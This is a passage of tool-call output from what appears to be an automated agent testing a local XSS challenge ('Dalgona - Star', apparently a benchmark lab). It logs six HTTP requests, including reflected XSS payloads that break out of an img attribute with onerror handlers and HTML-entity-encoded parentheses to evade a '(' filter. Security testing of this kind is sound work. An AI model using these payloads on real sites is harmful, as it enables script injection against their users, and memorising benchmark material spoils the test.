                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=confirm&#40;1&#41; x="">
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #3 ---
URL: http://127.0.0.1:33076/page?name=x%22+onerror%3Dalert%281%29+x%3D%22
Path: /page?name=x%22+onerror%3Dalert%281%29+x%3D%22
HTTPS: false
Status: 200
Size: 817 bytes
Duration: 25ms
request #3 packet (preview):
GET /page?name=x%22+onerror%3Dalert%281%29+x%3D%22 HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-3812328898.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:11:39 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '('</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>

Keyword Match [Sorry you can't use]:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: '('</div>
                                                       ^~~~~~~~~~~~~~~~~~~~         
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." ><img src="">
  24 |                 </form>


--- Request #4 ---
URL: http://127.0.0.1:33076/page?name=onerror
Path: /page?name=onerror
HTTPS: false
Status: 200
Size: 903 bytes
Duration: 216ms
request #4 packet (preview):
GET /page?name=onerror HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-3881760723.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:11:40 GMT
Content-Length: 903


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="onerror">
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #5 ---
URL: http://127.0.0.1:33076/page?name=alert
Path: /page?name=alert
HTTPS: false
Status: 200
Size: 901 bytes
Duration: 200ms
request #5 packet (preview):
GET /page?name=alert HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-2162245048.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:11:40 GMT
Content-Length: 901


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="alert">
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #6 ---
URL: http://127.0.0.1:33076/page?name=script
Path: /page?name=script
HTTPS: false
Status: 200
Size: 902 bytes
Duration: 206ms
request #6 packet (preview):
GET /page?name=script HTTP/1.1
Host: 127.0.0.1:33076
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/temp/http-response-4019013590.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 05 Dec 2026 16:11:40 GMT
Content-Length: 902


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="script">
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=x%22+onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B+x%3D%22 | 200 | 941 | 206ms | 
2 | /page?name=x%22+onerror%3Dconfirm%26%2340%3B1%26%2341%3B+x%3D%22 | 200 | 929 | 211ms | 
3 | /page?name=x%22+onerror%3Dalert%281%29+x%3D%22 | 200 | 817 | 25ms | 
4 | /page?name=onerror | 200 | 903 | 216ms | 
5 | /page?name=alert | 200 | 901 | 200ms | 
6 | /page?name=script | 200 | 902 | 206ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:6]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/aispace/1_session_20261206_bed09/task_plan-task6af0b73c-4f70-43e4-9ded-485bd7d65979_xss_反射与存储点验证/tool_calls/3_do_http_request_entity_bypass_probe/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/aispace/1_session_20261206_bed09/task_plan-task6af0b73c-4f70-43e4-9ded-485bd7d65979_xss_反射与存储点验证/tool_calls/3_do_http_request_entity_bypass_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/aispace/1_session_20261206_bed09/task_plan-task6af0b73c-4f70-43e4-9ded-485bd7d65979_xss_反射与存储点验证/tool_calls/3_do_http_request_entity_bypass_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/aispace/1_session_20261206_bed09/task_plan-task6af0b73c-4f70-43e4-9ded-485bd7d65979_xss_反射与存储点验证/tool_calls/3_do_http_request_entity_bypass_probe/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/aispace/1_session_20261206_bed09/task_plan-task6af0b73c-4f70-43e4-9ded-485bd7d65979_xss_反射与存储点验证/tool_calls/3_do_http_request_entity_bypass_probe/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/aispace/1_session_20261206_bed09/task_plan-task6af0b73c-4f70-43e4-9ded-485bd7d65979_xss_反射与存储点验证/tool_calls/3_do_http_request_entity_bypass_probe/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-000734_pid1394857/aispace/1_session_20261206_bed09/task_plan-task6af0b73c-4f70-43e4-9ded-485bd7d65979_xss_反射与存储点验证/tool_calls/3_do_http_request_entity_bypass_probe/manifest.json)
